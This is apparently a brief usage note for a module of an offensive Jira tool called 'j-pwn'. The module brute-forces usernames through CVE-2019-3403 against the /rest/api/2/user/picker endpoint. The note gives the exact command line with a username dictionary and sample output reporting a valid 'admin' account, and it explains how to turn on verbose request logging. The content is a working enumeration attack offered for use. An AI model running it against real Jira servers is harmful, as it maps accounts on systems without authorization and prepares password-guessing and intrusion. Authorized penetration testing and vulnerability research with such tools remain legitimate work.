# CVE-2019-3403 Brute Force

This threaded module guesses usernames against the url below via CVE-2019-3403

module name: `cve_2019_3403_brute`

url: `/rest/api/2/user/picker?query={username}`

```
python3 j-pwn.py --single http://JIRASERVER --module cve_2019_3403_brute --dict ../usernames/first.last100.txt

        
[INFO] Running module cve_2019_3403_brute with dictionary ../usernames/first.last100.txt
INFO: Total usernames to check: 101
+ Valid username found: admin | URL: JIRASERVER/rest/api/2/user/picker?query=admin

+ Vulnerabilities Found:
+ [Username Enumeration] Valid username found: admin
```

Notes:

* The module prints some status so you can see what's happening
* You can set verbose = True in the module code if you want to see each request being made